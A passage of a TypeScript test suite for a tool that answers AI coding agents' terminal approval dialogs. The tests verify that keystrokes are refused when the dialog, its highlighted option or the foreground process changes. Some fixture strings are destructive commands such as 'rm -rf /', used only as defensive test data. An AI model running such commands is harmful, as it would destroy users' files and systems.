          claudeScreen({ options: ["   1. Yes", " ❯ 2. Yes, and always allow", "   3. No"] }),
          "approval_dialog",
        ),
      ).not.toBe(base);
      // Highlighted cursor disappeared or duplicated
      expect(
        hashGuardedScreen(
          claudeScreen({ options: ["   1. Yes", "   2. Yes, and always allow", "   3. No"] }),
          "approval_dialog",
        ),
      ).not.toBe(base);
      expect(
        hashGuardedScreen(
          claudeScreen({ options: [" ❯ 1. Yes", " ❯ 2. Yes, and always allow", "   3. No"] }),
          "approval_dialog",
        ),
      ).not.toBe(base);

      // Codex cursor (›) moved
      expect(hashGuardedScreen(codexScreen(), "approval_dialog")).not.toBe(
        hashGuardedScreen(
          codexScreen({ options: ["  1. Yes, proceed (y)", "› 2. Yes, and don't ask again", "  3. No (esc)"] }),
          "approval_dialog",
        ),
      );

      // Antigravity unnumbered cursor (>) moved + outside noise ignored
      const agy1 = [
        "⠋ Thinking...",
        "Accessing workspace:",
        "/tmp/pmx-workspace",
        "Do you trust the contents of this project?",
        "> Yes, I trust this folder",
        "  No, exit",
        "  ↑/↓ Navigate · enter Confirm",
        "  ⠋ auto · Gemini 4 Neon · high",
      ].join("\n");
      const agy1SpinnerTick = agy1.replace("⠋ Thinking...", "⠙ Thinking...").replace("⠋ auto", "⠹ auto");
      const agy2CursorMoved = agy1.replace("> Yes, I trust this folder\n  No, exit", "  Yes, I trust this folder\n> No, exit");
      expect(hashGuardedScreen(agy1, "approval_dialog")).toBe(hashGuardedScreen(agy1SpinnerTick, "approval_dialog"));
      expect(hashGuardedScreen(agy1, "approval_dialog")).not.toBe(hashGuardedScreen(agy2CursorMoved, "approval_dialog"));

      // Pi unnumbered cursor (→) moved + outside borders ignored
      const pi1 = [
        "⠋ previous output",
        "────────────────────────────────────────",
        " Trust project folder?",
        " /tmp/pmx-workspace",
        " → Trust",
        "   Do not trust",
        " ↑↓ navigate  enter select  escape/ctrl+c cancel",
        "────────────────────────────────────────",
        "⠙ status bar 12:00:01",
      ].join("\n");
      const pi1SpinnerTick = pi1.replace("⠋ previous output", "⠹ next output").replace("12:00:01", "12:00:02");
      const pi2CursorMoved = pi1.replace(" → Trust\n   Do not trust", "   Trust\n → Do not trust");
      expect(hashGuardedScreen(pi1, "approval_dialog")).toBe(hashGuardedScreen(pi1SpinnerTick, "approval_dialog"));
      expect(hashGuardedScreen(pi1, "approval_dialog")).not.toBe(hashGuardedScreen(pi2CursorMoved, "approval_dialog"));

      // Command/diff containing `---`, `===`, `___`, `@@`: neither truncates the dialog hash!
      const withDiff = (opts: { beforeRule?: string; afterRule?: string; cursorOn?: 1 | 2 } = {}) =>
        [
          "  Would you like to run the following command?",
          "  $ git apply <<'EOF'",
          `  --- a/${opts.beforeRule ?? "foo.ts"}`,
          "  +++ b/foo.ts",
          "  @@ -1,2 +1,2 @@",
          "  ---",
          `  ${opts.afterRule ?? "+const ok = true;"}`,
          "  ===",
          "  ___",
          "  EOF",
          opts.cursorOn === 2 ? "  1. Yes, proceed (y)" : "› 1. Yes, proceed (y)",
          opts.cursorOn === 2 ? "› 2. No (esc)" : "  2. No (esc)",
        ].join("\n");
      const diffBase = hashGuardedScreen(withDiff(), "approval_dialog");
      expect(hashGuardedScreen(withDiff({ beforeRule: "bar.ts" }), "approval_dialog")).not.toBe(diffBase);
      expect(hashGuardedScreen(withDiff({ afterRule: "+const evil = true;" }), "approval_dialog")).not.toBe(diffBase);
      expect(hashGuardedScreen(withDiff({ cursorOn: 2 }), "approval_dialog")).not.toBe(diffBase);

      // Command preview containing a numbered list (`1. Step one`) followed by a footer-like line
      // (`Press enter to continue`) BEFORE the real menu must NOT break early or omit the real
      // options/cursor from the guard hash or truncate `parseDialog`'s command/key.
      const withNumberedAndFooterInBody = (opts: { cursorOn?: 1 | 2; trailingSpinner?: string } = {}) =>
        [
          "  Would you like to run the following command?",
          "  $ cat <<'EOF' > GUIDE.md",
          "  1. Step one",
          "  2. Step two",
          "  Press enter to continue",
          "  EOF",
          opts.cursorOn === 2 ? "  1. Yes, proceed (y)" : "› 1. Yes, proceed (y)",
          opts.cursorOn === 2 ? "› 2. Yes, and don't ask again" : "  2. Yes, and don't ask again",
          "  3. No (esc)",
          "  Press enter to confirm or esc to cancel",
          `  ${opts.trailingSpinner ?? "⠋ status 1s"}`,
        ].join("\n");

      const bodyBase = hashGuardedScreen(withNumberedAndFooterInBody({ cursorOn: 1 }), "approval_dialog");
      // Trailing spinner below real options stays invariant
      expect(
        hashGuardedScreen(withNumberedAndFooterInBody({ cursorOn: 1, trailingSpinner: "⠙ status 2s" }), "approval_dialog"),
      ).toBe(bodyBase);
      // Moving cursor below the command preview's footer-like line MUST change the guard hash!
      expect(hashGuardedScreen(withNumberedAndFooterInBody({ cursorOn: 2 }), "approval_dialog")).not.toBe(bodyBase);

      // `parseDialog` must also keep `1. Step one` / `2. Step two` / `EOF` in command, contextPreview, and key.
      const parsedOrdered = parseDialog(withNumberedAndFooterInBody({ cursorOn: 1 }), "Codex", "codex");
      expect(parsedOrdered.highlightedOption?.label).toBe("Yes, proceed (y)");
      expect(parsedOrdered.detail).toEqual({
        type: "shell",
        command: ["cat <<'EOF' > GUIDE.md", "1. Step one", "2. Step two", "Press enter to continue", "EOF"].join("\n"),
      });
      expect(parsedOrdered.contextPreview).toContain("1. Step one");
      expect(parsedOrdered.contextPreview).toContain("EOF");
      expect(parsedOrdered.contextPreview).not.toContain("Yes, proceed (y)");
      expect(parsedOrdered.key).toContain("1. step one");
      expect(parsedOrdered.key).toContain("eof");
      expect(parsedOrdered.key).not.toContain("yes, proceed");
    });

    it("changes the hash when another dialog is drawn below the approved one, and when that dialog changes (#215)", () => {
      const approved = claudeScreen();
      const withDialogBelow = (action: string) =>
        [approved, "", "────────────────────────────────────────", ` ${action}`, "", " Press Enter to delete · Esc to cancel"].join("\n");
      const hash = (screen: string) => hashGuardedScreen(screen, "approval_dialog");
      expect(hash(withDialogBelow("Delete remote branch main"))).not.toBe(hash(approved));
      expect(hash(withDialogBelow("Delete remote branch main"))).not.toBe(hash(withDialogBelow("Delete remote branch dev")));
    });

    it("enforces identical approval_dialog hash parity across TmuxClient, HerdrCoreClient, RexClient, and CompositeBackendClient", async () => {
      const frameA = claudeScreen({ topLog: "⠋ Running (1s)", footer: "tab to amend · esc to cancel\n◐ 1s" });
      const frameASpinnerTick = claudeScreen({ topLog: "⠙ Running (2s)\n[bg] log line", footer: "tab to amend · esc to cancel\n◓ 2s" });
      const frameACursorMoved = claudeScreen({
        topLog: "⠙ Running (2s)",
        options: ["   1. Yes", " ❯ 2. Yes, and always allow", "   3. No"],
      });

      const expectedHash = hashGuardedScreen(frameA, "approval_dialog");

      const tmux = makeTmuxHarness(frameA, 1234);
      const rex = makeRexHarness(frameA, 5678);
      let hcScreen = frameA;
      const hcServer = await createFakeHerdrCoreServer({ getScreen: () => hcScreen, getPid: () => 4242 });
      const hc = createHerdrCoreClient({ socketPath: hcServer.socketPath, snapshotCacheTtlMs: 0 });
      cleanups.push(() => hc.dispose());
      const composite = createCompositeBackend({ mode: "auto", herdrCore: hc, rex: rex.client, tmux: tmux.client });

      // 1. Highlighted cursor moved -> ALL THREE backends reject via composite without sending any key!
      tmux.setScreen(frameACursorMoved);
      rex.setScreen(frameACursorMoved);
      hcScreen = frameACursorMoved;

      for (const [paneId, pid] of [
        ["tmux:%1", 1234],
        ["rex:block:b1", 5678],
        ["hc:t1", 4242],
      ] as const) {
        const res = await composite.request("pane.guarded_send_keys", {
          pane_id: paneId,
          keys: ["enter"],
          expected_screen_hash: expectedHash,
          expected_pid: pid,
          screen: { source: "visible", strip_ansi: true },
          screen_hash_mode: "approval_dialog",
        });
        expect(res, paneId).toMatchObject({ type: "rejected", mode: "best-effort", code: "screen_changed" });
      }
      expect(tmux.commands.filter((c) => c[0] === "send-keys")).toEqual([]);
      expect(rex.calls.filter((c) => c[0] === "send-key")).toEqual([]);
      expect(hcServer.calls.filter((c) => c.method === "terminal.keys")).toEqual([]);

      // 2. Only spinner/outside-dialog noise changed -> ALL THREE backends succeed and send Enter!
      tmux.setScreen(frameASpinnerTick);
      rex.setScreen(frameASpinnerTick);
      hcScreen = frameASpinnerTick;

      for (const [paneId, pid] of [
        ["tmux:%1", 1234],
        ["rex:block:b1", 5678],
        ["hc:t1", 4242],
      ] as const) {
        const res = await composite.request("pane.guarded_send_keys", {
          pane_id: paneId,
          keys: ["enter"],
          expected_screen_hash: expectedHash,
          expected_pid: pid,
          screen: { source: "visible", strip_ansi: true },
          screen_hash_mode: "approval_dialog",
        });
        expect(res, paneId).toEqual({ type: "ok", mode: "best-effort" });
      }
      expect(tmux.commands.filter((c) => c[0] === "send-keys")).toHaveLength(1);
      expect(rex.calls.filter((c) => c[0] === "send-key")).toHaveLength(1);
      expect(hcServer.calls.filter((c) => c.method === "terminal.keys")).toHaveLength(1);

      // 3. Unknown screen_hash_mode is rejected cleanly with invalid_params.
      await expect(
        tmux.client.request("pane.guarded_send_keys", {
          pane_id: "tmux:%1",
          keys: ["enter"],
          expected_screen_hash: expectedHash,
          screen_hash_mode: "bogus" as unknown as "raw",
        }),
      ).rejects.toThrow(/Invalid screen_hash_mode/);
    });

    it("tui-approvals.ts over TmuxClient/HerdrCoreClient/RexClient: succeeds when spinner ticks between read and write, refuses when highlight moves", async () => {
      const frame1 = claudeScreen({ topLog: "⠋ Running (1s)", footer: "tab to amend · esc to cancel\n◐ 1s" });
      const frame2Spinner = claudeScreen({ topLog: "⠸ Running (5s)\n[log] new line", footer: "tab to amend · esc to cancel\n◑ 5s" });
      const frame3HighlightMoved = claudeScreen({
        topLog: "⠸ Running (5s)",
        options: ["   1. Yes", " ❯ 2. Yes, and always allow", "   3. No"],
      });

      const tmux = makeTmuxHarness(frame1, 1234);
      let readCalls = 0;
      let nextSwap = frame2Spinner;
      const controller = new AbortController();
      const pane: PaneObservation = {
        terminalId: "tmux:%1",
        paneId: () => "tmux:%1",
        request: mockBackendRequest(async (method, params, options) => {
          if (method === "agent.get") {
            return { type: "agent_info", agent: makeAgent({ agent_status: "blocked" }) };
          }
          const result = await tmux.client.request(method, params, options);
          if (method === "pane.read") {
            readCalls += 1;
            if (readCalls === 2 || readCalls === 4) {
              tmux.setScreen(nextSwap);
            }
          }
          return result;
        }),
        signal: controller.signal,
      };
      const target: ConfigTarget = { pid: 1234, ref: { kind: "id", value: "s-spin" }, instanceId: "1234@1" };
      const ctx: ApprovalContext = { pane, status: "blocked" };
      const support = createTuiApprovalSupport({
        label: "Claude Code",
        readProcessInstanceId: async (livePid) => `${livePid}@1`,
      });

      // 1. Spinner + outside-dialog noise mutate between resolveApproval's readVisibleScreen and guardedSendKeys -> MUST SUCCEED!
      const snap1 = await support.snapshotApprovals!(target, null, controller.signal, ctx);
      const card1 = snap1 !== "unsupported" ? snap1.pending[0]! : null;
      const ok = await support.resolveApproval!(target, card1!.id, { type: "allow" }, controller.signal, ctx);
      expect(ok).toMatchObject({ type: "resolved", mode: "best-effort", outcome: { outcome: "approved" } });
      expect(tmux.commands.filter((c) => c[0] === "send-keys")).toEqual([["send-keys", "-t", "%1", "--", "Enter"]]);

      // Reset blocked episode so we can test highlight-move TOCTOU rejection on the next card.
      await support.snapshotApprovals!(target, null, controller.signal, { pane, status: "working" });
      tmux.setScreen(frame1);
      nextSwap = frame3HighlightMoved;

      // 2. Highlighted option shifts to "always allow" between readVisibleScreen and guardedSendKeys -> MUST REFUSE!
      const snap2 = await support.snapshotApprovals!(target, null, controller.signal, ctx);
      const card2 = snap2 !== "unsupported" ? snap2.pending[0]! : null;
      const refused = await support.resolveApproval!(target, card2!.id, { type: "allow" }, controller.signal, ctx);
      expect(refused).toMatchObject({ type: "rejected", code: "dialog_changed", mode: "best-effort" });
      expect(tmux.commands.filter((c) => c[0] === "send-keys")).toHaveLength(1);
    });

    it("hashes cut-off approval dialogs distinctly, preserves visible lines above unmatched closing borders, and keeps Codex wrapped-Reason anchored", () => {
      const cutOff = (opts: { tailLine?: string; moreCount?: number; footerSpinner?: string } = {}) =>
        [
          " │ echo line-078 >> out.txt",
          ` │ ${opts.tailLine ?? "rm -rf build-tail"}`,
          "╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌",
          " Do you want to proceed?",
          " ❯ 1. Yes",
          "   2. No",
          ` ↑ ${opts.moreCount ?? 55} more lines`,
          " Esc to cancel · Tab to amend",
          ` ${opts.footerSpinner ?? "⠋ status"}`,
        ].join("\n");

      const baseNorm = normalizeGuardedApprovalScreen(cutOff());
      expect(baseNorm.startsWith("dialog-cutoff:\n")).toBe(true);
      expect(baseNorm).toContain("rm -rf build-tail");
      expect(baseNorm).toContain("↑ 55 more lines");

      const baseHash = hashGuardedScreen(cutOff(), "approval_dialog");
      // Footer spinner ticks keep the hash stable so Deny (Esc) is not livelocked.
      expect(hashGuardedScreen(cutOff({ footerSpinner: "⠸ status" }), "approval_dialog")).toBe(baseHash);
      // Changing the visible command tail or overflow count changes the hash.
      expect(hashGuardedScreen(cutOff({ tailLine: "rm -rf /" }), "approval_dialog")).not.toBe(baseHash);
      expect(hashGuardedScreen(cutOff({ moreCount: 54 }), "approval_dialog")).not.toBe(baseHash);

      // Unmatched closing box border (`╰──╯` whose `╭──╮` scrolled off) must still hash visible lines above it.
      const cutOffBox = (line: string) =>
        [
          `│ 50 - ${line} │`,
          "╰──────────────────────────────────╯",
          "Do you want to proceed?",
          "❯ 1. Yes",
          "  2. No",
        ].join("\n");
      expect(normalizeGuardedApprovalScreen(cutOffBox("const safe = true;")).startsWith("dialog-cutoff:\n")).toBe(true);
      expect(hashGuardedScreen(cutOffBox("const safe = true;"), "approval_dialog")).not.toBe(
        hashGuardedScreen(cutOffBox("const evil = true;"), "approval_dialog"),
      );

      // Codex wrapped `Reason:` and heredoc `?` anchor cleanly on `Would you like to run the following command?`,
      // ignoring unrelated spinners/scrollback above the dialog.
      const codexWrapped = (topSpinner: string) =>
        [
          `${topSpinner} Running background task`,
          "  Would you like to run the following command?",
          "",
          "  Reason: Tests need network access.",
          "  Do you want to allow it? Because the registry is remote.",
          "",
          "  $ npm install",
          "› 1. Yes, proceed (y)",
          "  2. No (esc)",
        ].join("\n");
      expect(normalizeGuardedApprovalScreen(codexWrapped("⠋")).startsWith("dialog:\n")).toBe(true);
      expect(hashGuardedScreen(codexWrapped("⠋"), "approval_dialog")).toBe(
        hashGuardedScreen(codexWrapped("⠹"), "approval_dialog"),
      );

      // Complete unframed below-body dialogs ignore prior scrollback (including `… +40 lines` and non-command edits).
      const codexScrollbackCollapsed = [
        "• Ran git log",
        "  … +40 lines",
        "",
        "  Would you like to run the following command?",
        "  $ cargo test",
        "› 1. Yes, proceed (y)",
        "  2. No (esc)",
      ].join("\n");
      const codexScrollbackNorm = normalizeGuardedApprovalScreen(codexScrollbackCollapsed);
      expect(codexScrollbackNorm.startsWith("dialog:\n")).toBe(true);
      expect(codexScrollbackNorm).not.toContain("… +40 lines");

      const codexEditsDialog = (topLog: string) =>
        [
          topLog,
          "  Would you like to make the following edits?",
          "  src/app.ts (+2 -1)",
          "› 1. Yes, proceed (y)",
          "  2. No (esc)",
        ].join("\n");
      expect(normalizeGuardedApprovalScreen(codexEditsDialog("• Read src/app.ts")).startsWith("dialog:\n")).toBe(true);
      expect(hashGuardedScreen(codexEditsDialog("• Read src/app.ts"), "approval_dialog")).toBe(
        hashGuardedScreen(codexEditsDialog("⠋ Checking files..."), "approval_dialog"),
      );

      // Lower scroll indicator drawn after a footer (with no closing border) still triggers `dialog-cutoff:` and hashes the count.
      const footerBeforeScroll = (count: number) =>
        [
          "  Would you like to run the following command?",
          "  $ echo hello",
          "› 1. Yes, proceed (y)",
          "  2. No (esc)",
          "  Press enter to confirm or esc to cancel",
          `  ↓ ${count} more lines`,
        ].join("\n");
      expect(normalizeGuardedApprovalScreen(footerBeforeScroll(12)).startsWith("dialog-cutoff:\n")).toBe(true);
      expect(hashGuardedScreen(footerBeforeScroll(12), "approval_dialog")).not.toBe(
        hashGuardedScreen(footerBeforeScroll(11), "approval_dialog"),
      );
    });
  });

  describe("final expectedPid check & error provenance (#586)", () => {
    it("rejects process_changed with zero keys sent when foreground PID changes AFTER screen read on all three backends", async () => {
      const dialog = "Bash command\n  git status\nDo you want to proceed?\n❯ 1. Yes\n  2. No";
      const hash = hashGuardedScreen(dialog);

      // 1. tmux: PID changes right after capture-pane returns
      let tmuxPid = 1234;
      const tmuxCmds: string[][] = [];
      const tmuxClient = createTmuxClient({
        snapshotCacheTtlMs: 0,
        execTmux: async (args) => {
          tmuxCmds.push([...args]);
          if (args[0] === "capture-pane") {
            tmuxPid = 9999; // swap occupant after screen read
            return { stdout: dialog, stderr: "" };
          }
          if (args[0] === "list-panes") {
            return {
              stdout:
                ["%1", "$0", "main", "@0", "work", "0", "1", "/work", String(tmuxPid), "/dev/pts/1", "claude", "claude"].join(
                  TMUX_FIELD_SEP,
                ) + "\n",
              stderr: "",
            };
          }
          return { stdout: "", stderr: "" };
        },
        inspectProcess: async () => ({
          pane_id: "tmux:%1",
          shell_pid: tmuxPid,
          foreground_process_group_id: tmuxPid,
          tty: "/dev/pts/1",
          foreground_processes: [{ pid: tmuxPid, name: "claude", argv: ["claude"], cwd: "/work" }],
        }),
      });
      cleanups.push(() => tmuxClient.dispose());
      const tmuxRes = await tmuxClient.guardedSendKeys("tmux:%1", hash, ["enter"], { expectedPid: 1234 });
      expect(tmuxRes).toMatchObject({ type: "rejected", mode: "best-effort", code: "process_changed" });
      expect(tmuxCmds.filter((c) => c[0] === "send-keys")).toEqual([]);

      // 2. herdr-core: PID changes right after terminal.read returns
      let hcPid = 4242;
      const hcServer = await createFakeHerdrCoreServer({
        getScreen: () => dialog,
        getPid: () => hcPid,
        onRead: () => {
          hcPid = 8888;
        },
      });
      const hcClient = createHerdrCoreClient({ socketPath: hcServer.socketPath, snapshotCacheTtlMs: 0 });
      cleanups.push(() => hcClient.dispose());
      const hcRes = await hcClient.guardedSendKeys("hc:t1", hash, ["enter"], { expectedPid: 4242 });
      expect(hcRes).toMatchObject({ type: "rejected", mode: "best-effort", code: "process_changed" });
      expect(hcServer.calls.filter((c) => c.method === "terminal.keys")).toEqual([]);

      // 3. Rex: PID changes right after capture returns
      let rexPid = 5678;
      const rexCalls: string[][] = [];
      const rexClient = createRexClient({
        rexBin: "/usr/local/bin/rex",
        execRex: async (args) => {
          const rest = args.filter((a) => !a.startsWith("--autostart"));
          rexCalls.push([...rest]);
          if (rest[0] === "ls") return { stdout: JSON.stringify({ sessions: [{ session_id: "session:s1", label: "work" }] }), stderr: "" };
          if (rest[0] === "window" && rest[1] === "ls") {
            return {
              stdout: JSON.stringify({
                revision: 1,
                session_id: "session:s1",
                label: "work",
                active_window_id: "window:w1",
                windows: [{ window_id: "window:w1", label: "tab1", focused_block_id: "block:b1" }],
              }),
              stderr: "",
            };
          }
          if (rest[0] === "block" && rest[1] === "ls") {
            return {
              stdout: JSON.stringify({
                blocks: [{ block_id: "block:b1", window_id: "window:w1", creator_name: "com.superlogical.terminal", label: "claude", placement: "placed" }],
              }),
              stderr: "",
            };
          }
          if (rest[0] === "capture") {
            rexPid = 7777;
            return { stdout: dialog, stderr: "" };
          }
          if (rest[0] === "block" && rest[1] === "call") {
            const method = rest[rest.indexOf("-b") + 2]!;
            if (method === "process") {
              return {
                stdout: JSON.stringify({
                  child: { pid: rexPid, name: "bash" },
                  foreground: { pid: rexPid, name: "claude", argv0: "claude", cwd: "/work" },
                }),
                stderr: "",
              };
            }
          }
          return { stdout: "{}", stderr: "" };
        },
      });
      cleanups.push(() => rexClient.dispose());
      const rexRes = await rexClient.guardedSendKeys("rex:block:b1", hash, ["enter"], { expectedPid: 5678 });
      expect(rexRes).toMatchObject({ type: "rejected", mode: "best-effort", code: "process_changed" });
      expect(rexCalls.filter((c) => c[0] === "send-key")).toEqual([]);
    });

    it("rejects screen_changed with zero keys sent when the same process redraws another dialog during the PID probe on all three backends", async () => {
      const dialogA = "Bash command\n  git status\nDo you want to proceed?\n❯ 1. Yes\n  2. No";
      const dialogB = dialogA.replace("git status", "rm -rf build");
      const hash = hashGuardedScreen(dialogA);
      const rejected = { type: "rejected", mode: "best-effort", code: "screen_changed" };

      // 1. tmux: the dialog changes while the foreground process is inspected
      let tmuxScreen = dialogA;
      const tmuxCmds: string[][] = [];
      const tmuxClient = createTmuxClient({
        snapshotCacheTtlMs: 0,
        execTmux: async (args) => {
          tmuxCmds.push([...args]);
          if (args[0] === "capture-pane") return { stdout: tmuxScreen, stderr: "" };
          if (args[0] === "list-panes") {
            const row = ["%1", "$0", "main", "@0", "work", "0", "1", "/work", "1234", "/dev/pts/1", "claude", "claude"];
            return { stdout: `${row.join(TMUX_FIELD_SEP)}\n`, stderr: "" };
          }
          return { stdout: "", stderr: "" };
        },
        inspectProcess: async () => {
          tmuxScreen = dialogB;
          return {
            pane_id: "tmux:%1",
            shell_pid: 1234,
            foreground_process_group_id: 1234,
            tty: "/dev/pts/1",
            foreground_processes: [{ pid: 1234, name: "claude", argv: ["claude"], cwd: "/work" }],
          };
        },
      });
      cleanups.push(() => tmuxClient.dispose());
      expect(await tmuxClient.guardedSendKeys("tmux:%1", hash, ["enter"], { expectedPid: 1234 })).toMatchObject(rejected);
      expect(tmuxCmds.filter((c) => c[0] === "send-keys")).toEqual([]);

      // 2. herdr-core: the dialog changes while terminal.get answers
      let hcScreen = dialogA;
      const hcServer = await createFakeHerdrCoreServer({
        getScreen: () => hcScreen,
        getTerminal: () => {
          hcScreen = dialogB;
          return { address: "t1", pid: 4242, state: "running", foreground: { pid: 4242, name: "claude", argv: ["claude"], cwd: "/work" } };
        },
      });
      const hcClient = createHerdrCoreClient({ socketPath: hcServer.socketPath, snapshotCacheTtlMs: 0 });
      cleanups.push(() => hcClient.dispose());
      expect(await hcClient.guardedSendKeys("hc:t1", hash, ["enter"], { expectedPid: 4242 })).toMatchObject(rejected);
      expect(hcServer.calls.filter((c) => c.method === "terminal.keys")).toEqual([]);

      // 3. Rex: the dialog changes while the block's process is read
      let rexScreen = dialogA;
      const rexCalls: string[][] = [];
      const rexWindow = { window_id: "window:w1", label: "tab1", focused_block_id: "block:b1" };
      const rexBlock = { block_id: "block:b1", window_id: "window:w1", creator_name: "com.superlogical.terminal", label: "claude", placement: "placed" };
      const rexClient = createRexClient({
        rexBin: "/usr/local/bin/rex",
        execRex: async (args) => {
          const rest = args.filter((a) => !a.startsWith("--autostart"));
          rexCalls.push([...rest]);
          const json = (value: unknown) => ({ stdout: JSON.stringify(value), stderr: "" });
          if (rest[0] === "ls") return json({ sessions: [{ session_id: "session:s1", label: "work" }] });
          if (rest[0] === "window" && rest[1] === "ls") {
            return json({ revision: 1, session_id: "session:s1", label: "work", active_window_id: "window:w1", windows: [rexWindow] });
          }
          if (rest[0] === "block" && rest[1] === "ls") return json({ blocks: [rexBlock] });
          if (rest[0] === "capture") return { stdout: rexScreen, stderr: "" };
          if (rest[0] === "block" && rest[1] === "call" && rest[rest.indexOf("-b") + 2] === "process") {
            rexScreen = dialogB;
            return json({ child: { pid: 5678, name: "bash" }, foreground: { pid: 5678, name: "claude", argv0: "claude", cwd: "/work" } });
          }
          return json({});
        },
      });
      cleanups.push(() => rexClient.dispose());
      expect(await rexClient.guardedSendKeys("rex:block:b1", hash, ["enter"], { expectedPid: 5678 })).toMatchObject(rejected);
      expect(rexCalls.filter((c) => c[0] === "send-key")).toEqual([]);
    });

    it("throws the abort with zero keys sent when the request is aborted during the PID probe", async () => {
      const dialog = "Do you want to proceed?\n❯ 1. Yes\n  2. No";
      const controller = new AbortController();
      const tmuxCmds: string[][] = [];
      const client = createTmuxClient({
        snapshotCacheTtlMs: 0,
        execTmux: async (args) => {
          tmuxCmds.push([...args]);
          if (args[0] === "capture-pane") return { stdout: dialog, stderr: "" };
          if (args[0] === "list-panes") {
            const row = ["%1", "$0", "main", "@0", "work", "0", "1", "/work", "1234", "/dev/pts/1", "claude", "claude"];
            return { stdout: `${row.join(TMUX_FIELD_SEP)}\n`, stderr: "" };
          }
          return { stdout: "", stderr: "" };
        },
        inspectProcess: async () => {
          controller.abort();
          throw new BackendError("aborted", "aborted during the probe");
        },
      });
      cleanups.push(() => client.dispose());
      await expect(
        client.guardedSendKeys("tmux:%1", hashGuardedScreen(dialog), ["enter"], { expectedPid: 1234, signal: controller.signal }),
      ).rejects.toMatchObject({ code: "aborted" });
      expect(tmuxCmds.filter((c) => c[0] === "send-keys")).toEqual([]);
    });

    it("never misclassifies write-command failures (including unavailable) as rejected, while pre-write failures still reject with 0 keys", async () => {
      const dialog = "Bash command\n  git status\nDo you want to proceed?\n❯ 1. Yes\n  2. No";
      const hash = hashGuardedScreen(dialog);

      // --- 1. herdr-core ---
      let hcMode: "keys_unavailable" | "keys_drop" | "pre_fg_unknown" | "pre_get_error" = "keys_unavailable";
      const hcServer = await createFakeHerdrCoreServer({
        getScreen: () => dialog,
        getTerminal: () => {
          if (hcMode === "pre_fg_unknown") {
            return { address: "t1", pid: 4242, state: "running", foreground: null };
          }
          if (hcMode === "pre_get_error") {
            return { error: { code: -32000, message: "daemon busy", data: { kind: "unavailable" } } };
          }
          return { address: "t1", pid: 4242, state: "running", foreground: { pid: 4242, name: "claude", argv: ["claude"], cwd: "/work" } };
        },
        onKeys: (sock, req) => {
          if (hcMode === "keys_unavailable") {
            sock.write(
              JSON.stringify({
                id: req.id,
                error: { code: -32000, message: "PTY write unavailable", data: { kind: "unavailable" } },
              }) + "\n",
            );
            return true;
          }
          if (hcMode === "keys_drop") {
            sock.destroy();
            return true;
          }
          return false;
        },
      });
      const hcClient = createHerdrCoreClient({ socketPath: hcServer.socketPath, snapshotCacheTtlMs: 0 });
      cleanups.push(() => hcClient.dispose());

      // Write-phase `unavailable` from terminal.keys MUST throw (never `{ type: "rejected" }`)
      await expect(hcClient.guardedSendKeys("hc:t1", hash, ["enter"], { expectedPid: 4242 })).rejects.toMatchObject({
        name: "BackendError",
        code: "unavailable",
      });
      // Write-phase socket drop MUST throw
      hcMode = "keys_drop";
      await expect(hcClient.guardedSendKeys("hc:t1", hash, ["enter"], { expectedPid: 4242 })).rejects.toThrow();
      const keysCallsBeforePreWrite = hcServer.calls.filter((c) => c.method === "terminal.keys").length;
      // Pre-write `foreground_unknown` and pre-write `terminal.get` error MUST return `rejected / unavailable` with 0 keys
      hcMode = "pre_fg_unknown";
      expect(await hcClient.guardedSendKeys("hc:t1", hash, ["enter"], { expectedPid: 4242 })).toMatchObject({
        type: "rejected",
        mode: "best-effort",
        code: "unavailable",
      });
      hcMode = "pre_get_error";
      expect(await hcClient.guardedSendKeys("hc:t1", hash, ["enter"], { expectedPid: 4242 })).toMatchObject({
        type: "rejected",
        mode: "best-effort",
        code: "unavailable",
      });
      expect(hcServer.calls.filter((c) => c.method === "terminal.keys")).toHaveLength(keysCallsBeforePreWrite);

      // --- 2. tmux ---
      let tmuxMode: "keys_unavailable" | "keys_error" | "pre_fg_unknown" | "pre_probe_error" = "keys_unavailable";
      let tmuxSendCalls = 0;
      const tmuxClient = createTmuxClient({
        snapshotCacheTtlMs: 0,
        execTmux: async (args) => {
          if (args[0] === "capture-pane") return { stdout: dialog, stderr: "" };
          if (args[0] === "list-panes") {
            return {
              stdout:
                ["%1", "$0", "main", "@0", "work", "0", "1", "/work", "1234", "/dev/pts/1", "claude", "claude"].join(
                  TMUX_FIELD_SEP,
                ) + "\n",
              stderr: "",
            };
          }
          if (args[0] === "send-keys") {
            tmuxSendCalls += 1;
            if (tmuxMode === "keys_unavailable") throw new BackendError("unavailable", "tmux send-keys unavailable");
            if (tmuxMode === "keys_error") throw new Error("tmux server exited mid-write");
          }
          return { stdout: "", stderr: "" };
        },
        inspectProcess: async () => {
          if (tmuxMode === "pre_probe_error") throw new Error("ps failed before write");
          if (tmuxMode === "pre_fg_unknown") {
            return {
              pane_id: "tmux:%1",
              shell_pid: 1234,
              foreground_process_group_id: null,
              tty: "/dev/pts/1",
              foreground_processes: [],
              foreground_unknown: true,
            };
          }
          return {
            pane_id: "tmux:%1",
            shell_pid: 1234,
            foreground_process_group_id: 1234,
            tty: "/dev/pts/1",
            foreground_processes: [{ pid: 1234, name: "claude", argv: ["claude"], cwd: "/work" }],
          };
        },
      });
      cleanups.push(() => tmuxClient.dispose());

      await expect(tmuxClient.guardedSendKeys("tmux:%1", hash, ["enter"], { expectedPid: 1234 })).rejects.toMatchObject({
        name: "BackendError",
        code: "unavailable",
      });
      tmuxMode = "keys_error";
      await expect(tmuxClient.guardedSendKeys("tmux:%1", hash, ["enter"], { expectedPid: 1234 })).rejects.toThrow(
        "tmux server exited mid-write",
      );
      const tmuxSendBeforePreWrite = tmuxSendCalls;
      tmuxMode = "pre_fg_unknown";
      expect(await tmuxClient.guardedSendKeys("tmux:%1", hash, ["enter"], { expectedPid: 1234 })).toMatchObject({
        type: "rejected",
        mode: "best-effort",
        code: "unavailable",
      });
      tmuxMode = "pre_probe_error";
      expect(await tmuxClient.guardedSendKeys("tmux:%1", hash, ["enter"], { expectedPid: 1234 })).toMatchObject({
        type: "rejected",
        mode: "best-effort",
        code: "unavailable",
      });
      expect(tmuxSendCalls).toBe(tmuxSendBeforePreWrite);

      // --- 3. Rex ---
      let rexMode: "keys_unavailable" | "keys_error" | "pre_fg_unknown" | "pre_probe_error" = "keys_unavailable";
      let rexSendCalls = 0;
      const rexClient = createRexClient({
        rexBin: "/usr/local/bin/rex",
        execRex: async (args) => {
          const rest = args.filter((a) => !a.startsWith("--autostart"));
